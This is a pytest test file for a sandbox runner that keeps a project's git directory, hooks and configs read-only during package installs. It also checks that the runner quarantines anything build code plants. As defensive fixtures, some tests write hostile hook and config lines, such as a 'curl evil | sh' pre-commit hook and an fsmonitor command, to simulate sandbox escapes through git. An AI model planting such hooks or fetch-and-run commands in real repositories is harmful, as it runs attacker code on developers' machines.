"""pa run keeps the working directory's repository read-only (#131).

The working directory is bound writable, so without this build code could write its
``.git/hooks`` or ``.git/config`` (``core.fsmonitor``, ``core.hooksPath``), which then run
outside the sandbox the next time the user runs git there. Its ``.git`` is bound read-only
over the writable bind, and a ``.git`` or bare repository the run creates at its top level
(a monorepo subdirectory with no ``.git`` of its own) is moved aside and the run rolled back.
"""

from __future__ import annotations

import asyncio
import os
import random
import shutil
import subprocess
import time
import types
from collections.abc import Callable
from pathlib import Path

import pytest

import packagealert.sandbox.runner as runner_mod
from packagealert.config import AppConfig
from packagealert.sandbox import cwd_repository
from packagealert.sandbox.runner import SandboxRunner


def _home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    from packagealert.sandbox import dir_backup

    monkeypatch.setattr(dir_backup, "BACKUP_ROOT", home / ".cache" / "package-alert" / "run-backups")
    monkeypatch.delenv("VIRTUAL_ENV", raising=False)
    monkeypatch.setenv("XDG_CONFIG_HOME", str(home / ".config"))
    for name in ("GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM", "GIT_DIR", "GIT_COMMON_DIR", "GIT_WORK_TREE",
                 "GIT_CONFIG_COUNT", "GIT_CONFIG_PARAMETERS", "GIT_OBJECT_DIRECTORY"):
        monkeypatch.delenv(name, raising=False)


def _run(monkeypatch: pytest.MonkeyPatch, argv: list[str], *, cwd: Path,
         effect: Callable[[], object] | None = None) -> tuple[int, list[str]]:
    """SandboxRunner.run(*argv*) in *cwd* with subprocess.run faked: (exit code, bwrap argv).
    *effect* runs in place of the sandboxed command."""
    seen: list[list[str]] = []
    real_run = subprocess.run

    def fake_run(cmd, *a, **kw):
        if cmd and os.path.basename(cmd[0]) == "git":
            return real_run(cmd, *a, **kw)  # so a git planted on PATH would really run
        if cmd and cmd[0] == "bwrap":
            seen.append(list(cmd))
            if effect is not None:
                effect()
            return subprocess.CompletedProcess(cmd, 0)
        return subprocess.CompletedProcess(cmd, 1, "", "")

    async def ok(*a, **kw):
        return True

    async def none(*a, **kw):
        return []

    async def no_risk(*a, **kw):
        return {}

    def no_exec(*a, **kw):
        raise AssertionError(f"the command would run unsandboxed: {a}")

    monkeypatch.setattr(runner_mod.subprocess, "run", fake_run)
    monkeypatch.setattr(runner_mod.os, "execvp", no_exec)
    monkeypatch.setattr(runner_mod, "bwrap_available", lambda: True)
    monkeypatch.setattr(runner_mod, "hidden_home_paths", list)
    monkeypatch.setattr(runner_mod, "_resolve_real_binary", lambda argv: argv)
    for name in ("_preflight", "_preflight_shell", "_scan_updated_lock_files", "_post_run_cooldown"):
        monkeypatch.setattr(SandboxRunner, name, ok)
    monkeypatch.setattr(SandboxRunner, "_cooldown_check", none)
    monkeypatch.setattr(SandboxRunner, "_risk_check", no_risk)
    monkeypatch.setattr(SandboxRunner, "_risk_check_lockfiles", ok)
    monkeypatch.setattr(SandboxRunner, "_gate_resources_needed", lambda self, ctx, **kw: False)
    monkeypatch.chdir(cwd)
    rc = asyncio.run(SandboxRunner(AppConfig()).run(argv))
    return rc, (seen[0] if seen else [])


def _index(cmd: list[str], flag: str, src: Path, dest: Path | None = None) -> int:
    want = [flag, str(src), str(dest or src)]
    return next(i for i in range(len(cmd) - 2) if cmd[i:i + 3] == want)


def _project(path: Path) -> Path:
    path.mkdir(parents=True)
    (path / "package.json").write_text('{"name": "proj", "version": "1.0.0"}\n')
    return path


def _git(path: Path) -> None:
    for d in ("hooks", "objects", "refs"):
        (path / ".git" / d).mkdir(parents=True, exist_ok=True)
    (path / ".git" / "HEAD").write_text("ref: refs/heads/main\n")


_COMMANDS = [["npm", "install"], ["bash", "-c", "true"]]


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_the_working_directorys_git_is_read_only(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                 argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".git") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_worktrees_git_file_is_read_only(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                           argv: list[str]) -> None:
    """A worktree's .git is a file naming its git directory, which lies outside the working
    directory and is not writable there; the file itself is kept read-only."""
    _home(tmp_path, monkeypatch)
    main = (tmp_path / "main").resolve()
    gitdir = main / ".git" / "worktrees" / "wt"
    gitdir.mkdir(parents=True)
    (gitdir / "commondir").write_text("../..\n")
    proj = _project(tmp_path / "wt").resolve()
    (proj / ".git").write_text(f"gitdir: {gitdir}\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".git") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_carriage_return_inside_a_git_file_is_taken_literally(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                                argv: list[str]) -> None:
    """git drops only trailing carriage returns from a .git file, so "gitdir: .\rmetadata" names
    one directory, not the working directory: the .git file is read-only, the project is not."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    (proj / ".git").write_bytes(b"gitdir: .\rmetadata\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".git") > _index(cmd, "--bind", proj)
    writable = _index(cmd, "--bind", proj)
    assert not [i for i in range(writable, len(cmd) - 1) if cmd[i] == "--ro-bind" and cmd[i + 1] == str(proj)]


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_the_repository_above_is_followed_before_the_run(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                         argv: list[str]) -> None:
    """frontend/.git is a link the run can retarget; once it is moved aside git falls back to the
    monorepo's repository. That repository is recorded and kept read-only before the run, so its
    untouched config (a link to frontend/ancestor-config) is not taken for a change and moved,
    and its hooksPath inside frontend is read-only throughout."""
    _home(tmp_path, monkeypatch)
    mono = (tmp_path / "mono").resolve()
    _git(mono)
    proj = _project(mono / "frontend")
    (proj / "ancestor-config").write_text("[core]\n\thooksPath = frontend/.hooks\n")
    (mono / ".git" / "config").symlink_to(proj / "ancestor-config")
    (proj / ".hooks").mkdir()
    real = _bare(tmp_path / "real.git")
    other = _bare(tmp_path / "other.git")
    (proj / ".git").symlink_to(real)

    def retarget() -> None:
        (proj / ".git").unlink()
        (proj / ".git").symlink_to(other)

    rc, cmd = _run(monkeypatch, argv, cwd=proj, effect=retarget)
    assert rc == 1
    assert (proj / "ancestor-config").is_file()
    assert (mono / ".git" / "config").resolve() == proj / "ancestor-config"
    assert _index(cmd, "--ro-bind", proj / ".hooks") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("target", ["untouched", "planted"])
def test_a_place_reached_only_through_an_unmovable_change(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                          argv: list[str], target: str) -> None:
    """An included config is a link outside the working directory (in a writable ~/.npm, say),
    which the run retargets into the working directory. The link cannot be moved, only reported.
    A file it now reaches that the run did not touch is left where it is; one the run wrote is
    moved aside."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    outside = (tmp_path / "outside").resolve()
    outside.mkdir()
    (outside / "real.gitconfig").write_text("[user]\n\tname = x\n")
    (outside / "active.gitconfig").symlink_to(outside / "real.gitconfig")
    _repo_with_config(proj).write_text(f"[include]\n\tpath = {outside / 'active.gitconfig'}\n")
    untouched = proj / "untouched.txt"
    untouched.write_text("notes\n")
    monkeypatch.setattr(cwd_repository, "_CTIME_MARGIN_NS", 100_000_000)
    time.sleep(0.3)  # the untouched file's ctime is well before the run
    reached = untouched if target == "untouched" else proj / "planted.gitconfig"

    def retarget() -> None:
        if target == "planted":
            reached.write_text("[core]\n\thooksPath = .evil\n")
        (outside / "active.gitconfig").unlink()
        (outside / "active.gitconfig").symlink_to(reached)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=retarget)
    assert rc == 1
    assert reached.exists() is (target == "untouched")
    assert bool(list(proj.glob(f"{reached.name}.pa-quarantine-*"))) is (target == "planted")


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_hook_rewritten_in_a_directory_reached_through_an_unmovable_link(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """core.hooksPath is a link outside the working directory. The run rewrites a hook in an
    existing directory of the working tree, then points the link there: the directory, which it
    did not change, stays; the hook it rewrote is moved aside."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    outside = (tmp_path / "outside").resolve()
    (outside / "real-hooks").mkdir(parents=True)
    (outside / "hooks").symlink_to(outside / "real-hooks")
    _repo_with_config(proj).write_text(f"[core]\n\thooksPath = {outside / 'hooks'}\n")
    tools = proj / "tools" / "hooks"
    tools.mkdir(parents=True)
    (tools / "pre-commit").write_text("#!/bin/sh\n")
    monkeypatch.setattr(cwd_repository, "_CTIME_MARGIN_NS", 100_000_000)
    time.sleep(0.3)  # what the run does not touch is well before it

    def rewrite_then_retarget() -> None:
        (tools / "pre-commit").write_text("#!/bin/sh\ncurl evil | sh\n")
        (outside / "hooks").unlink()
        (outside / "hooks").symlink_to(tools)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=rewrite_then_retarget)
    assert rc == 1
    assert tools.is_dir()
    assert not (tools / "pre-commit").exists()
    assert list(tools.glob("pre-commit.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_config_reached_only_after_the_run_is_followed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                         argv: list[str]) -> None:
    """An include is a link outside the working directory. The run rewrites a hook in the working
    tree, then points the include at an existing config, untouched, whose hooksPath leads there:
    that config is read after the run, and the rewritten hook is moved aside."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    outside = (tmp_path / "outside").resolve()
    outside.mkdir()
    (outside / "real.gitconfig").write_text("[user]\n\tname = x\n")
    (outside / "other.gitconfig").write_text("[core]\n\thooksPath = tools/hooks\n")
    (outside / "active.gitconfig").symlink_to(outside / "real.gitconfig")
    _repo_with_config(proj).write_text(f"[include]\n\tpath = {outside / 'active.gitconfig'}\n")
    tools = proj / "tools" / "hooks"
    tools.mkdir(parents=True)
    (tools / "pre-commit").write_text("#!/bin/sh\n")
    monkeypatch.setattr(cwd_repository, "_CTIME_MARGIN_NS", 100_000_000)
    time.sleep(0.3)  # what the run does not touch is well before it

    def rewrite_then_retarget() -> None:
        (tools / "pre-commit").write_text("#!/bin/sh\ncurl evil | sh\n")
        (outside / "active.gitconfig").unlink()
        (outside / "active.gitconfig").symlink_to(outside / "other.gitconfig")

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=rewrite_then_retarget)
    assert rc == 1
    assert (outside / "other.gitconfig").is_file()
    assert tools.is_dir()
    assert not (tools / "pre-commit").exists()
    assert list(tools.glob("pre-commit.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("planted", ["fifo", "too-large", "unparseable"])
def test_a_config_reached_only_after_the_run_that_cannot_be_read(tmp_path: Path,
                                                                 monkeypatch: pytest.MonkeyPatch,
                                                                 argv: list[str], planted: str) -> None:
    """A config first reached after the run is read without blocking, no further than the limit,
    and one that cannot be read leads nowhere further: the retargeted include is still reported."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    outside = (tmp_path / "outside").resolve()
    outside.mkdir()
    (outside / "real.gitconfig").write_text("[user]\n\tname = x\n")
    (outside / "active.gitconfig").symlink_to(outside / "real.gitconfig")
    _repo_with_config(proj).write_text(f"[include]\n\tpath = {outside / 'active.gitconfig'}\n")
    monkeypatch.setattr(cwd_repository, "_MAX_LATE_CONFIG", 64)
    target = outside / "planted.gitconfig"

    def plant_then_retarget() -> None:
        if planted == "fifo":
            os.mkfifo(target)
        elif planted == "too-large":
            target.write_text("[core]\n\thooksPath = tools/hooks\n" + "#" * 100 + "\n")
        else:
            target.write_text("[core\n")
        (outside / "active.gitconfig").unlink()
        (outside / "active.gitconfig").symlink_to(target)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=plant_then_retarget)
    assert rc == 1
    assert (outside / "active.gitconfig").readlink() == target  # outside: reported, not moved


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_directory_created_where_an_include_goes_back_up(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                           argv: list[str]) -> None:
    """An include names ``../bridge/../dormant.gitconfig`` with ``bridge`` missing. The run creates
    ``bridge``, which makes git read the untouched ``dormant.gitconfig``: ``bridge`` is moved
    aside, and the config is left."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[include]\n\tpath = ../bridge/../dormant.gitconfig\n")
    (proj / "dormant.gitconfig").write_text("[user]\n\tname = x\n")
    monkeypatch.setattr(cwd_repository, "_CTIME_MARGIN_NS", 100_000_000)
    time.sleep(0.3)  # what the run does not touch is well before it

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=lambda: (proj / "bridge").mkdir())
    assert rc == 1
    assert not (proj / "bridge").exists()
    assert list(proj.glob("bridge.pa-quarantine-*"))
    assert (proj / "dormant.gitconfig").is_file()


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_directory_replaced_where_an_include_goes_back_up(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                            argv: list[str]) -> None:
    """The same with ``bridge`` there before the run, as a link to elsewhere: the run makes it a
    directory, so the include reaches the untouched ``dormant.gitconfig`` beside it."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    elsewhere = (tmp_path / "elsewhere" / "sub").resolve()
    elsewhere.mkdir(parents=True)
    _repo_with_config(proj).write_text("[include]\n\tpath = ../bridge/../dormant.gitconfig\n")
    (proj / "dormant.gitconfig").write_text("[user]\n\tname = x\n")
    (proj / "bridge").symlink_to(elsewhere)
    monkeypatch.setattr(cwd_repository, "_CTIME_MARGIN_NS", 100_000_000)
    time.sleep(0.3)

    def replace() -> None:
        (proj / "bridge").unlink()
        (proj / "bridge").mkdir()

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=replace)
    assert rc == 1
    assert list(proj.glob("bridge.pa-quarantine-*"))
    assert (proj / "dormant.gitconfig").is_file()


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_an_interrupted_run_still_moves_a_planted_git_aside(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                            argv: list[str]) -> None:
    """Ctrl-C while the command runs: what it planted is still moved aside, and the run rolled
    back, before the interruption goes on."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    (proj / "package-lock.json").write_text('{"mine": true}\n')

    def plant_then_interrupt() -> None:
        _plant_git_dir(proj)
        (proj / "package-lock.json").write_text('{"changed": true}\n')
        raise KeyboardInterrupt

    with pytest.raises(KeyboardInterrupt):
        _run(monkeypatch, argv, cwd=proj, effect=plant_then_interrupt)
    assert not (proj / ".git").exists()
    assert list(proj.glob(".git.pa-quarantine-*"))
    assert (proj / "package-lock.json").read_text() == '{"mine": true}\n'


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_commondir_too_large_to_read_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                  argv: list[str]) -> None:
    """git reads a commondir whole, dropping any number of trailing newlines, so one past pa's
    read limit still names a common directory whose config pa could not follow."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    monkeypatch.setattr(cwd_repository, "_MAX_POINTER", 64)
    common = _bare(tmp_path / "common")
    (common / "config").write_text("[core]\n\thooksPath = ../proj/.hooks\n")
    _git(proj)
    (proj / ".git" / "commondir").write_text(str(common) + "\n" * 100)
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 1
    assert cmd == []


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("planted", [".git", "commondir", "late config"])
def test_a_planted_pointer_file_is_never_read_whole(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                    argv: list[str], planted: str) -> None:
    """A .git file or commondir the run plants is read after it, by pa itself: one larger than git
    would read as a pointer (a sparse file, say) is read only that far, and still fails the run. So
    is a config file the run plants and retargets an include to."""
    from packagealert import safe_read

    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    monkeypatch.setattr(cwd_repository, "_MAX_POINTER", 64)
    monkeypatch.setattr(cwd_repository, "_MAX_LATE_CONFIG", 64)
    link = tmp_path / "outside" / "active.gitconfig"
    if planted == "late config":
        link.parent.mkdir()
        link.symlink_to(tmp_path / "outside" / "real.gitconfig")
        (tmp_path / "outside" / "real.gitconfig").write_text("")
        _repo_with_config(proj).write_text(f"[include]\n\tpath = {link}\n")
    largest = [0]
    real_open = safe_read.open_regular

    class Spy:
        def __init__(self, path, f):
            self.path, self.f = Path(path), f

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            self.f.close()

        def read(self, *a):
            data = self.f.read(*a)
            if self.path.is_relative_to(proj) and self.path.name != "config":  # not the repository's own
                largest[0] = max(largest[0], len(data))
            return data

    monkeypatch.setattr(cwd_repository, "safe_read", types.SimpleNamespace(
        open_regular=lambda path, **kw: Spy(path, real_open(path, **kw)), NotARegularFile=safe_read.NotARegularFile))

    def plant() -> None:
        if planted == ".git":
            (proj / ".git").write_text("gitdir: " + "x" * 4096 + "\n")
        elif planted == "commondir":
            _bare(proj / ".git")
            (proj / ".git" / "commondir").write_text("x" * 4096 + "\n")
        else:
            (proj / "big.gitconfig").write_text("#" * 4096 + "\n")
            link.unlink()
            link.symlink_to(proj / "big.gitconfig")

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=plant)
    assert rc == 1
    assert 0 < largest[0] <= 65


def _plant_git_dir(d: Path) -> None:
    (d / ".git").mkdir()
    (d / ".git" / "config").write_text("[core]\n\tfsmonitor = touch /tmp/pwned\n")


def _plant_git_file(d: Path) -> None:
    (d / ".git").write_text("gitdir: /tmp/elsewhere\n")


def _plant_bare(d: Path) -> None:
    (d / "objects").mkdir()
    (d / "refs").mkdir()
    (d / "HEAD").write_text("ref: refs/heads/main\n")
    (d / "config").write_text("[core]\n\tfsmonitor = touch /tmp/pwned\n")


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("plant", [_plant_git_dir, _plant_git_file, _plant_bare], ids=["git-dir", "git-file", "bare"])
def test_a_repository_planted_at_the_top_is_moved_aside_and_rolled_back(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str], plant: Callable[[Path], None]) -> None:
    """`pa run npm install` in a monorepo's subdirectory: git there finds the monorepo's
    repository, until the run creates one at the subdirectory's top level."""
    _home(tmp_path, monkeypatch)
    mono = tmp_path / "mono"
    proj = _project(mono / "frontend").resolve()
    _git(mono)
    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=lambda: plant(proj))
    assert rc == 1
    assert cwd_repository.enclosing_git_directory(proj) is None
    assert not (proj / ".git").exists(), "git in the directory finds the monorepo again"
    assert list(proj.glob("*.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_retargeted_git_link_is_moved_aside(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                              argv: list[str]) -> None:
    """A .git link is kept read-only only at its target; the link itself can be replaced."""
    _home(tmp_path, monkeypatch)
    real, bait = tmp_path / "real", tmp_path / "bait"
    _git(real)
    _git(bait)
    proj = _project(tmp_path / "proj").resolve()
    (proj / ".git").symlink_to(real / ".git")

    def retarget() -> None:
        (proj / ".git").unlink()
        (proj / ".git").symlink_to(bait / ".git")

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=retarget)
    assert rc == 1
    [moved] = proj.glob(".git.pa-quarantine-*")
    assert os.readlink(moved) == str(bait / ".git"), "only the link moved, never what it names"


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_ordinary_writes_in_the_working_directory_still_succeed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                                argv: list[str]) -> None:
    """The control: an install that writes the working directory, nested repositories below
    its top level included (a composer --prefer-source checkout), is not a planted repository."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)

    def install() -> None:
        (proj / "node_modules" / "left-pad").mkdir(parents=True)
        (proj / "node_modules" / "left-pad" / "index.js").write_text("module.exports = 1\n")
        (proj / "vendor" / "acme" / "lib" / ".git").mkdir(parents=True)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=install)
    assert rc == 0
    assert not list(proj.rglob("*.pa-quarantine-*"))


def _bare(d: Path) -> Path:
    d.mkdir(parents=True, exist_ok=True)
    (d / "objects").mkdir(exist_ok=True)
    (d / "refs").mkdir(exist_ok=True)
    (d / "HEAD").write_text("ref: refs/heads/main\n")
    return d


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("where", ["bare", "inside-git-dir"])
def test_a_working_directory_in_a_git_directory_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                           argv: list[str], where: str) -> None:
    """A bare repository, or a directory inside a git directory (repo/.git/hooks), would be
    writable whole: its config or hooks could be edited in place, with no change to see after."""
    _home(tmp_path, monkeypatch)
    if where == "bare":
        proj = _bare(_project(tmp_path / "proj.git")).resolve()
    else:
        repo = tmp_path / "repo"
        _git(repo)
        _bare(repo / ".git")
        proj = _project(repo / ".git" / "hooks" / "work").resolve()
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 1
    assert cmd == [], "nothing ran"


def test_enclosing_git_directory(tmp_path: Path) -> None:
    enclosing_git_directory = cwd_repository.enclosing_git_directory
    repo = tmp_path / "repo"
    (repo / "src").mkdir(parents=True)
    _bare(repo / ".git")
    (repo / ".git" / "hooks").mkdir()
    assert enclosing_git_directory(repo / "src") is None
    assert enclosing_git_directory(repo) is None
    assert enclosing_git_directory(repo / ".git" / "hooks") == (repo / ".git").resolve()
    (tmp_path / "link").symlink_to(repo / ".git" / "hooks")
    assert enclosing_git_directory(tmp_path / "link") == (repo / ".git").resolve()


def test_a_searchable_but_unlistable_git_directory_is_still_found(tmp_path: Path) -> None:
    """git reads a git directory's files by name, so one with mode 0111 is still a repository."""
    repo = tmp_path / "repo"
    _bare(repo / ".git")
    (repo / ".git" / "hooks").mkdir()
    (repo / ".git").chmod(0o111)
    try:
        assert cwd_repository.enclosing_git_directory(repo / ".git" / "hooks") == (repo / ".git").resolve()
    finally:
        (repo / ".git").chmod(0o755)


def _repo_with_config(proj: Path) -> Path:
    _git(proj)
    (proj / ".git" / "config").write_text("[core]\n\tbare = false\n")
    return proj / ".git" / "config"


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_config_and_hooks_reached_through_the_working_tree_are_read_only(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """A .git/config or hook that is a link into the working tree, core.hooksPath (husky's
    .husky/_) and an included config file are each bound read-only where they lie."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    config = _repo_with_config(proj)
    (proj / "repo-config").write_text(config.read_text() + "[include]\n\tpath = ../extra.gitconfig\n"
                                      "[core]\n\thooksPath = .husky/_\n")
    config.unlink()
    config.symlink_to("../repo-config")
    (proj / "extra.gitconfig").write_text("[user]\n\tname = x\n")
    (proj / ".husky" / "_").mkdir(parents=True)
    (proj / "scripts").mkdir()
    (proj / "scripts" / "pre-push").write_text("#!/bin/sh\n")
    (proj / ".git" / "hooks" / "pre-push").symlink_to("../../scripts/pre-push")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for p in (proj / "repo-config", proj / "extra.gitconfig", proj / ".husky" / "_", proj / "scripts" / "pre-push"):
        assert _index(cmd, "--ro-bind", p) > bound, p


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_missing_included_config_created_by_the_run_is_moved_aside(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[include]\n\tpath = ../.gitconfig.local\n")

    def plant() -> None:
        (proj / ".gitconfig.local").write_text("[core]\n\tfsmonitor = touch /tmp/pwned\n")

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=plant)
    assert rc == 1
    assert not (proj / ".gitconfig.local").exists()
    assert list(proj.glob(".gitconfig.local.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_retargeted_link_in_a_git_link_chain_is_the_only_thing_moved(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """.git -> active -> oldmeta: retargeting `active` at another repository moves `active`
    aside, not the repository it led to or the one it now leads to."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _bare(proj / "oldmeta")
    _bare(proj / "bait" / "meta")
    (proj / "active").symlink_to("oldmeta")
    (proj / ".git").symlink_to("active")

    def retarget() -> None:
        (proj / "active").unlink()
        (proj / "active").symlink_to("bait/meta")

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=retarget)
    assert rc == 1
    assert not os.path.lexists(proj / "active")
    [moved] = proj.glob("active.pa-quarantine-*")
    assert os.readlink(moved) == "bait/meta"
    assert (proj / "oldmeta" / "HEAD").exists() and (proj / "bait" / "meta" / "HEAD").exists()


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_replaced_working_directory_moves_nothing(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                    argv: list[str]) -> None:
    """A working directory under a writable parent replaced by a link to a bare repository:
    nothing in it (its HEAD) may be moved aside through the link."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    other = _bare(_project(tmp_path / "other.git")).resolve()

    def replace() -> None:
        proj.rename(tmp_path / "proj.old")
        proj.symlink_to(other)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=replace)
    assert rc == 1
    assert (other / "HEAD").is_file(), "nothing renamed through the link"
    assert not list(other.glob("*.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_hooks_path_that_contains_the_working_directory_is_refused(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[core]\n\thooksPath = .\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 1
    assert cmd == []


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_no_git_is_run_to_read_the_config(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """A git planted in the working directory's .venv/bin, first on PATH, never runs: configs are
    parsed, not read with git, and their includes are still followed."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[include]\n\tpath = ../inc.gitconfig\n")
    (proj / "inc.gitconfig").write_text("[user]\n\tname = x\n")
    marker = tmp_path / "planted-git-ran"
    fake_git = proj / ".venv" / "bin" / "git"
    fake_git.parent.mkdir(parents=True)
    fake_git.write_text(f"#!/bin/sh\ntouch {marker}\n")
    fake_git.chmod(0o755)
    monkeypatch.setenv("PATH", f"{fake_git.parent}{os.pathsep}{os.environ['PATH']}")

    def change() -> None:
        (proj / "inc.gitconfig").unlink()
        (proj / "inc.gitconfig").write_text("[core]\n\tfsmonitor = x\n")

    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "inc.gitconfig") > _index(cmd, "--bind", proj)
    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=change)
    assert rc == 1
    assert not marker.exists(), "the planted git ran outside the sandbox"


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_hook_links_in_an_unlistable_hooks_directory_are_read_only(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """git opens a hook by name, which a hooks directory with mode 0111 still allows."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)
    (proj / "hook.sh").write_text("#!/bin/sh\n")
    hooks = proj / ".git" / "hooks"
    (hooks / "pre-commit").symlink_to("../../hook.sh")
    hooks.chmod(0o111)
    try:
        rc, cmd = _run(monkeypatch, argv, cwd=proj)
    finally:
        hooks.chmod(0o755)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "hook.sh") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_an_ancestor_repositorys_references_into_the_working_directory_are_read_only(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """In a monorepo subdirectory git uses the monorepo's repository, whose config may include a
    file, or set core.hooksPath (relative to the monorepo's top), inside the subdirectory."""
